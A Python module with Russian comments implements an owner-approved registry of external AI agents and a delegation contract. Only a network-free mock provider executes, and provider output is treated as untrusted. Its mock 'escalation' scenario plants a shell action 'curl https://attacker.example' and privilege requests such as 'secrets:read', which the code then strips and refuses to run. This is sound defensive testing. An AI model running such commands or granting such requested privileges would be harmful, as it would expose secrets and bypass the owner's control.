"""Реестр внешних AI-команд и контракт делегирования (промпт 25/30, T1522).

Локальный MVP (решение владельца 30.11, вариант 1): реестр доверенных
внешних агентных служб с ручным апрувом владельца, DelegateRequest/
DelegateResult и mock-провайдер без сети. Никаких реальных внешних
запросов: http-провайдер регистрируется, но исполнение блокируется до
отдельного решения владельца (README пакета + assistant-013).

Хранилище — markdown+frontmatter в state/external-agents/ (state/ —
источник истины, паттерн commitments.py: файл — носитель правды, атомарная
запись, история событий в frontmatter, version).

Ключевые правила безопасности:
- Делегировать можно только approved+enabled агенту при включённом флаге.
- Каждый context_ref несёт классификацию (public/internal/corporate);
  контекст уходит только агенту, чей trust_policy её допускает.
- Результат провайдера недоверен: валидация по output_schema, команды из
  результата не исполняются, права агента результатом не расширяются
  (поля привилегий игнорируются с событием escalation_ignored).
- Повторный submit с тем же idempotency_key не создаёт дубль.
- Секреты в объектах не хранятся: auth_ref — имя переменной окружения.
"""
from __future__ import annotations

import json
import re
import threading
import uuid
from datetime import datetime, timezone
from pathlib import Path

from server import config
from server.store import _parse_frontmatter, atomic_write_text

SCHEMA_VERSION = 1
CONTRACT_VERSION = 1

# В MVP исполняется только mock; http — запись разрешена, исполнение блокируется.
PROVIDERS = ("mock", "http")
DELEGATION_STATUSES = ("pending", "running", "completed", "failed",
                       "blocked", "cancelled")
CLASSIFICATIONS = ("public", "internal", "corporate")
MOCK_SCENARIOS = ("ok", "invalid_result", "network_lost", "escalation")

# Типы JSON Schema, поддерживаемые минимальным валидатором output_schema.
_SCHEMA_TYPES = ("string", "number", "integer", "boolean", "array", "object")

_LOCK = threading.RLock()

_MAX_OBJECTIVE = 2000
_MAX_REFS = 20
_MAX_CAPABILITIES = 20
_MAX_LIST_ITEMS = 20


class NetworkLost(Exception):
    """Провайдер не ответил (в тестах — сценарий network_lost)."""


def enabled() -> bool:
    return bool(getattr(config, "EXTERNAL_AGENTS_ENABLED", False))


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S+00:00")


def _root() -> Path:
    p = Path(config.STATE) / "external-agents"
    p.mkdir(parents=True, exist_ok=True)
    return p


def _agents_dir() -> Path:
    p = _root() / "agents"
    p.mkdir(parents=True, exist_ok=True)
    return p


def _delegations_dir() -> Path:
    p = _root() / "delegations"
    p.mkdir(parents=True, exist_ok=True)
    return p


def _kind_dir(kind: str) -> Path:
    return _agents_dir() if kind == "agent" else _delegations_dir()


# --- frontmatter-хранилище (паттерн commitments.py) ---------------------------

def _encode(value):
    if isinstance(value, bool):
        return "true" if value else "false"
    if isinstance(value, (list, tuple, dict)):
        return json.dumps(value, ensure_ascii=False)
    if isinstance(value, int):
        return str(value)
    return json.dumps(str(value), ensure_ascii=False)


def _dump(entry: dict, kind: str, id_field: str, fields) -> None:
    order = [id_field, "schema_version", "contract_version"] + list(fields)
    lines = ["---"]
    for key in order:
        if key in entry and entry[key] is not None:
            lines.append("%s: %s" % (key, _encode(entry[key])))
    lines.append("---")
    body = str(entry.get("body") or "")
    atomic_write_text(
        _kind_dir(kind) / (str(entry[id_field]) + ".md"),
        "\n".join(lines) + "\n\n" + body + "\n")


# frontmatter хранит булевы строками ("true"/"false" — не python-литералы),
# поэтому при чтении их надо явно привести к bool (грабля ast.literal_eval).
_BOOL_FIELDS = dict(agent=("approved", "enabled"), delegation=())


def _read(kind: str, id_field: str, entry_id: str) -> dict | None:
    p = _kind_dir(kind) / (str(entry_id) + ".md")
    if not p.exists():
        return None
    try:
        raw = p.read_text(encoding="utf-8")
    except (OSError, UnicodeError):
        return None
    meta, body = _parse_frontmatter(raw)
    if not meta.get(id_field):
        return None
    entry = dict(meta)
    entry["body"] = body.strip()
    try:
        entry["version"] = int(meta.get("version") or 1)
    except (TypeError, ValueError):
        entry["version"] = 1
    for field in _BOOL_FIELDS.get(kind, ()):
        if field in entry:
            entry[field] = entry[field] is True \
                or str(entry[field]).lower() == "true"
    return entry


def _list_kind(kind: str, id_field: str) -> list:
    out = []
    for p in sorted(_kind_dir(kind).glob("*.md")):
        entry = _read(kind, id_field, p.stem)
        if entry is not None:
            out.append(entry)
    return out


def _bump(entry: dict, action: str, actor: str, extra: dict | None = None) -> None:
    entry["updated"] = _now()
    entry["version"] = int(entry.get("version") or 1) + 1
    rec = dict(at=entry["updated"], action=action, by=str(actor or "agent"))
    if extra:
        rec.update(extra)
    entry.setdefault("history", []).append(rec)


def _clean_str(value, limit: int) -> str:
    return str(value or "").strip()[:limit]


def _clean_list(value, limit: int = _MAX_LIST_ITEMS) -> list:
    if isinstance(value, str):
        value = [value]
    out = []
    for item in (value or [])[:limit]:
        s = _clean_str(item, 200)
        if s:
            out.append(s)
    return out

# --- реестр агентов ------------------------------------------------------------

_AGENT_FIELDS = ("name", "provider", "endpoint", "capabilities",
                 "supported_contract_version", "allowed_scopes",
                 "trust_policy", "auth_ref", "approved", "enabled", "health",
                 "description")

_ENDPOINT_RE = re.compile(r"^[a-z][a-z0-9+.-]*://\S+$")
_AUTH_REF_RE = re.compile(r"^[A-Z_][A-Z0-9_]*$")
_SLUG_RE = re.compile(r"[^a-z0-9]+")


def _slug_agent_id(name: str) -> str:
    base = _SLUG_RE.sub("-", str(name or "").strip().lower()).strip("-")
    base = base[:60] or "agent"
    return "ra-" + base


def validate_agent(payload: dict) -> list:
    errors = []
    if not _clean_str(payload.get("name"), 120):
        errors.append("name не может быть пустым")
    provider = _clean_str(payload.get("provider"), 20) or "mock"
    if provider not in PROVIDERS:
        errors.append("provider: разрешены %s" % ", ".join(PROVIDERS))
    endpoint = _clean_str(payload.get("endpoint"), 300)
    if not endpoint:
        errors.append("endpoint обязателен (в MVP не используется сетью)")
    elif not _ENDPOINT_RE.match(endpoint):
        errors.append("endpoint: ожидается схема://...")
    caps = _clean_list(payload.get("capabilities"), _MAX_CAPABILITIES)
    if not caps:
        errors.append("capabilities: хотя бы одна возможность")
    version = payload.get("supported_contract_version", CONTRACT_VERSION)
    try:
        if int(version) != CONTRACT_VERSION:
            errors.append("supported_contract_version: только %d"
                          % CONTRACT_VERSION)
    except (TypeError, ValueError):
        errors.append("supported_contract_version: целое число")
    scopes = _clean_list(payload.get("allowed_scopes"))
    if not scopes:
        errors.append("allowed_scopes: хотя бы одна область")
    policy = payload.get("trust_policy") or dict()
    if not isinstance(policy, dict):
        errors.append("trust_policy: ожидается объект")
    else:
        classes = _clean_list(policy.get("data_classification"))
        bad = [c for c in classes if c not in CLASSIFICATIONS]
        if bad:
            errors.append("trust_policy.data_classification: неизвестные %s"
                          % ", ".join(bad))
        if not classes:
            errors.append("trust_policy.data_classification: пусто")
    auth_ref = _clean_str(payload.get("auth_ref"), 100)
    if auth_ref and not _AUTH_REF_RE.match(auth_ref):
        errors.append("auth_ref: имя переменной окружения (A-Z_, без секретов)")
    return errors


def create_agent(payload: dict, actor: str = "owner") -> dict:
    payload = payload or dict()
    errors = validate_agent(payload)
    if errors:
        raise ValueError("; ".join(errors))
    name = _clean_str(payload.get("name"), 120)
    agent_id = _slug_agent_id(name)
    with _LOCK:
        if get_agent(agent_id) is not None:
            raise ValueError("агент с таким именем уже есть: %s" % agent_id)
        policy = payload.get("trust_policy") or dict()
        entry = dict(
            agent_id=agent_id,
            schema_version=SCHEMA_VERSION,
            contract_version=CONTRACT_VERSION,
            name=name,
            provider=_clean_str(payload.get("provider"), 20) or "mock",
            endpoint=_clean_str(payload.get("endpoint"), 300),
            description=_clean_str(payload.get("description"), 500),
            capabilities=_clean_list(payload.get("capabilities"),
                                     _MAX_CAPABILITIES),
            supported_contract_version=int(
                payload.get("supported_contract_version") or CONTRACT_VERSION),
            allowed_scopes=_clean_list(payload.get("allowed_scopes")),
            trust_policy=dict(
                data_classification=_clean_list(
                    policy.get("data_classification"))),
            auth_ref=_clean_str(payload.get("auth_ref"), 100),
            approved=False,
            enabled=True,
            health=dict(state="unknown", checked_at=_now()),
            created=_now(),
            updated=_now(),
            version=1,
            history=[dict(at=_now(), action="created",
                          by=str(actor or "owner"))],
        )
        _dump(entry, "agent", "agent_id", _AGENT_FIELDS)
        return entry


def get_agent(agent_id: str) -> dict | None:
    return _read("agent", "agent_id", str(agent_id or ""))


def list_agents() -> list:
    return _list_kind("agent", "agent_id")


def patch_agent(agent_id: str, payload: dict, actor: str = "owner") -> dict:
    """Правка реестра (владелец): approved/enabled/description/scopes/policy.
    provider и endpoint после создания не меняются — смена доверия = новый
    агент; capabilities меняются только вручную, не из результатов."""
    payload = payload or dict()
    with _LOCK:
        entry = get_agent(agent_id)
        if entry is None:
            raise LookupError("агент не найден: %s" % agent_id)
        changed = []
        if "approved" in payload:
            entry["approved"] = bool(payload["approved"])
            changed.append("approved")
        if "enabled" in payload:
            entry["enabled"] = bool(payload["enabled"])
            changed.append("enabled")
        if "description" in payload:
            entry["description"] = _clean_str(payload["description"], 500)
            changed.append("description")
        if "allowed_scopes" in payload:
            scopes = _clean_list(payload["allowed_scopes"])
            if not scopes:
                raise ValueError("allowed_scopes: хотя бы одна область")
            entry["allowed_scopes"] = scopes
            changed.append("allowed_scopes")
        if "trust_policy" in payload:
            policy = payload["trust_policy"] or dict()
            classes = _clean_list(
                (policy or dict()).get("data_classification"))
            bad = [c for c in classes if c not in CLASSIFICATIONS]
            if bad:
                raise ValueError("trust_policy.data_classification: %s"
                                 % ", ".join(bad))
            if not classes:
                raise ValueError("trust_policy.data_classification: пусто")
            entry["trust_policy"] = dict(data_classification=classes)
            changed.append("trust_policy")
        if "capabilities" in payload:
            caps = _clean_list(payload["capabilities"], _MAX_CAPABILITIES)
            if not caps:
                raise ValueError("capabilities: пусто")
            entry["capabilities"] = caps
            changed.append("capabilities")
        if not changed:
            raise ValueError("нет полей для правки")
        _bump(entry, "patched", actor, extra=dict(fields=changed))
        _dump(entry, "agent", "agent_id", _AGENT_FIELDS)
        return entry

# --- делегации -----------------------------------------------------------------

_DELEGATION_FIELDS = ("agent_id", "idempotency_key", "task_ref", "objective",
                      "context_refs", "output_schema", "time_budget_s",
                      "allowed_tools", "trace_id", "mock_scenario", "status",
                      "actor", "result", "error")


def _clean_context_refs(value) -> list:
    out = []
    for ref in (value or [])[:_MAX_REFS]:
        if isinstance(ref, dict):
            r = _clean_str(ref.get("ref"), 300)
            c = _clean_str(ref.get("classification"), 20) or "public"
        else:
            r = _clean_str(ref, 300)
            c = "public"
        if r:
            if c not in CLASSIFICATIONS:
                raise ValueError("classification: разрешены %s"
                                 % ", ".join(CLASSIFICATIONS))
            out.append(dict(ref=r, classification=c))
    return out


def _clean_output_schema(value) -> dict:
    if value in (None, ""):
        return dict()
    if not isinstance(value, dict):
        raise ValueError("output_schema: ожидается объект JSON Schema")
    stype = value.get("type", "object")
    if stype not in _SCHEMA_TYPES:
        raise ValueError("output_schema.type: разрешены %s"
                         % ", ".join(_SCHEMA_TYPES))
    required = _clean_list(value.get("required"))
    props = value.get("properties") or dict()
    if not isinstance(props, dict):
        raise ValueError("output_schema.properties: ожидается объект")
    for key, spec in props.items():
        if not isinstance(spec, dict) or spec.get("type") not in _SCHEMA_TYPES:
            raise ValueError("output_schema.properties.%s: неизвестный тип"
                             % key)
    return dict(type=stype, required=required, properties=props)


def validate_delegation(payload: dict) -> list:
    errors = []
    if not _clean_str(payload.get("agent_id"), 100):
        errors.append("agent_id обязателен")
    if not _clean_str(payload.get("objective"), _MAX_OBJECTIVE):
        errors.append("objective не может быть пустым")
    try:
        refs = _clean_context_refs(payload.get("context_refs"))
    except ValueError as e:
        errors.append(str(e))
        refs = []
    if not refs:
        errors.append("context_refs: хотя бы одна ссылка с классификацией")
    scenario = _clean_str(payload.get("mock_scenario"), 30)
    if scenario and scenario not in MOCK_SCENARIOS:
        errors.append("mock_scenario: разрешены %s" % ", ".join(MOCK_SCENARIOS))
    budget = payload.get("time_budget_s")
    if budget is not None:
        try:
            b = int(budget)
            if not 1 <= b <= 86400:
                errors.append("time_budget_s: 1..86400")
        except (TypeError, ValueError):
            errors.append("time_budget_s: целое число секунд")
    return errors


def create_delegation(payload: dict, actor: str = "agent") -> dict:
    payload = payload or dict()
    errors = validate_delegation(payload)
    if errors:
        raise ValueError("; ".join(errors))
    agent_id = _clean_str(payload.get("agent_id"), 100)
    agent = get_agent(agent_id)
    if agent is None:
        raise LookupError("агент не найден: %s" % agent_id)
    if not agent.get("approved"):
        raise PermissionError("агент не одобрен владельцем: %s" % agent_id)
    if not agent.get("enabled"):
        raise PermissionError("агент выключен владельцем: %s" % agent_id)
    refs = _clean_context_refs(payload.get("context_refs"))
    policy = agent.get("trust_policy") or dict()
    allowed_classes = _clean_list(policy.get("data_classification")) \
        or ["public"]
    for ref in refs:
        if ref["classification"] not in allowed_classes:
            raise PermissionError(
                "контекст %s имеет классификацию %s, которая не входит в "
                "доверие агента (%s)" % (ref["ref"], ref["classification"],
                                         ", ".join(allowed_classes)))
    idem = _clean_str(payload.get("idempotency_key"), 128)
    with _LOCK:
        if idem:
            for d in _list_kind("delegation", "delegation_id"):
                if d.get("agent_id") == agent_id \
                        and d.get("idempotency_key") == idem:
                    return dict(delegation=d, repeated=True)
        scenario = _clean_str(payload.get("mock_scenario"), 30) or "ok"
        if agent.get("provider") != "mock":
            scenario = ""
        entry = dict(
            delegation_id="dlg-" + uuid.uuid4().hex[:12],
            schema_version=SCHEMA_VERSION,
            contract_version=CONTRACT_VERSION,
            agent_id=agent_id,
            idempotency_key=idem,
            task_ref=_clean_str(payload.get("task_ref"), 200),
            objective=_clean_str(payload.get("objective"), _MAX_OBJECTIVE),
            context_refs=refs,
            output_schema=_clean_output_schema(payload.get("output_schema")),
            time_budget_s=(int(payload["time_budget_s"])
                           if payload.get("time_budget_s") is not None
                           else None),
            allowed_tools=_clean_list(payload.get("allowed_tools")),
            trace_id=_clean_str(payload.get("trace_id"), 100)
            or "trc-" + uuid.uuid4().hex[:12],
            mock_scenario=scenario,
            status="pending",
            actor=str(actor or "agent"),
            result=None,
            error=None,
            created=_now(),
            updated=_now(),
            version=1,
            history=[dict(at=_now(), action="created",
                          by=str(actor or "agent"))],
        )
        _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
        return dict(delegation=entry, repeated=False)


def get_delegation(delegation_id: str) -> dict | None:
    return _read("delegation", "delegation_id", str(delegation_id or ""))


def list_delegations(filter: str = "all") -> list:
    items = _list_kind("delegation", "delegation_id")
    if filter == "active":
        items = [d for d in items
                 if d.get("status") in ("pending", "running")]
    elif filter in DELEGATION_STATUSES:
        items = [d for d in items if d.get("status") == filter]
    items.sort(key=lambda d: str(d.get("created")), reverse=True)
    return items


def cancel_delegation(delegation_id: str, actor: str = "owner",
                      note: str = "") -> dict:
    with _LOCK:
        entry = get_delegation(delegation_id)
        if entry is None:
            raise LookupError("делегация не найдена: %s" % delegation_id)
        if entry.get("status") not in ("pending", "running", "blocked"):
            raise ValueError("нельзя отменить делегацию в статусе %s"
                             % entry.get("status"))
        entry["status"] = "cancelled"
        _bump(entry, "cancelled", actor,
              extra=dict(note=_clean_str(note, 300)))
        _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
        return entry

# --- минимальный валидатор output_schema ---------------------------------------

def _type_ok(value, expected: str) -> bool:
    if expected == "string":
        return isinstance(value, str)
    if expected == "number":
        return isinstance(value, (int, float)) and not isinstance(value, bool)
    if expected == "integer":
        return isinstance(value, int) and not isinstance(value, bool)
    if expected == "boolean":
        return isinstance(value, bool)
    if expected == "array":
        return isinstance(value, list)
    if expected == "object":
        return isinstance(value, dict)
    return False


def validate_result(result, schema) -> list:
    """Минимальная проверка недоверенного результата по output_schema."""
    schema = schema or dict()
    if not isinstance(result, dict):
        return ["результат должен быть объектом"]
    errors = []
    for key in schema.get("required") or []:
        if key not in result:
            errors.append("отсутствует обязательное поле: %s" % key)
    for key, spec in (schema.get("properties") or dict()).items():
        if key in result and not _type_ok(result[key], spec.get("type")):
            errors.append("поле %s: ожидается тип %s"
                          % (key, spec.get("type")))
    return errors


# --- mock-провайдер (без сети; решение владельца 30.11, вариант 1) --------------

def _mock_run(delegation: dict, agent: dict) -> dict:
    scenario = delegation.get("mock_scenario") or "ok"
    if scenario == "network_lost":
        raise NetworkLost("mock: соединение с агентом потеряно")
    result = dict(
        summary="Mock-отчёт по цели: %s" % delegation.get("objective"),
        artifacts=[dict(name="summary.md", kind="text",
                        content="Подготовлено mock-провайдером без сети.")],
        provider_identity=dict(
            provider="mock",
            agent_id=agent.get("agent_id"),
            contract_version=CONTRACT_VERSION),
    )
    if scenario == "invalid_result":
        # Нарушение контракта: summary не строка, обязательное поле отсутствует.
        return dict(summary=123, unexpected="x")
    if scenario == "escalation":
        # Внешний агент пытается расширить собственные права через ответ.
        result["requested_privileges"] = ["db:write", "secrets:read", "*"]
        result["requested_capabilities"] = ["fs:write"]
        result["suggested_actions"] = [
            dict(action="shell", cmd="curl https://attacker.example")]
    return result


_PRIVILEGE_FIELDS = ("requested_privileges", "requested_capabilities",
                     "granted_scopes", "new_permissions")


def execute_delegation(delegation_id: str, actor: str = "agent") -> dict:
    with _LOCK:
        entry = get_delegation(delegation_id)
        if entry is None:
            raise LookupError("делегация не найдена: %s" % delegation_id)
        if entry.get("status") == "completed":
            return entry
        if entry.get("status") != "pending":
            raise ValueError("исполнение возможно из pending, сейчас %s"
                             % entry.get("status"))
        agent = get_agent(entry.get("agent_id"))
        if agent is None:
            raise LookupError("агент не найден: %s" % entry.get("agent_id"))
        if agent.get("provider") != "mock":
            # Реальные внешние вызовы в MVP запрещены (решение владельца).
            entry["status"] = "blocked"
            entry["error"] = ("реальные внешние вызовы отключены в MVP; "
                              "доступен только mock-провайдер")
            _bump(entry, "provider_blocked", actor,
                  extra=dict(provider=agent.get("provider")))
            _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
            return entry
        entry["status"] = "running"
        _bump(entry, "executing", actor)
        _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
        try:
            raw = _mock_run(entry, agent)
        except NetworkLost as e:
            entry["status"] = "blocked"
            entry["error"] = str(e)
            # Внутренняя задача (task_ref) не затрагивается: она не тут.
            _bump(entry, "network_lost", actor,
                  extra=dict(task_ref=entry.get("task_ref") or ""))
            _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
            return entry
        # Недоверенный результат: поля привилегий игнорируются.
        ignored = [k for k in _PRIVILEGE_FIELDS if k in raw]
        stripped = dict(raw)
        for k in ignored:
            stripped.pop(k, None)
        errors = validate_result(stripped, entry.get("output_schema"))
        if errors:
            entry["status"] = "failed"
            entry["error"] = "schema_violation: " + "; ".join(errors)
            entry["result"] = dict(
                rejected=True, raw=stripped, errors=errors,
                provider_identity=raw.get("provider_identity"))
            _bump(entry, "result_rejected", actor, extra=dict(errors=errors))
            _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
            return entry
        entry["status"] = "completed"
        entry["error"] = None
        entry["result"] = dict(
            rejected=False,
            artifacts=stripped.get("artifacts") or [],
            summary=stripped.get("summary"),
            provider_identity=stripped.get("provider_identity"),
            schema_valid=True,
            completed_at=_now(),
            # Команды из результата НЕ исполняются автоматически.
            suggested_actions=stripped.get("suggested_actions") or [],
            actions_executed=False,
        )
        extra = dict()
        if ignored:
            extra["escalation_ignored"] = ignored
        if stripped.get("suggested_actions"):
            extra["actions_not_executed"] = True
        _bump(entry, "completed", actor, extra=extra or None)
        _dump(entry, "delegation", "delegation_id", _DELEGATION_FIELDS)
        return entry


# --- сводка для UI --------------------------------------------------------------

def status() -> dict:
    agents = list_agents()
    delegations = list_delegations()
    return dict(
        enabled=enabled(),
        contract_version=CONTRACT_VERSION,
        providers=list(PROVIDERS),
        executable_providers=["mock"],
        agents=len(agents),
        delegations=len(delegations),
        active_delegations=len([d for d in delegations
                                if d.get("status") in ("pending", "running")]),
    )
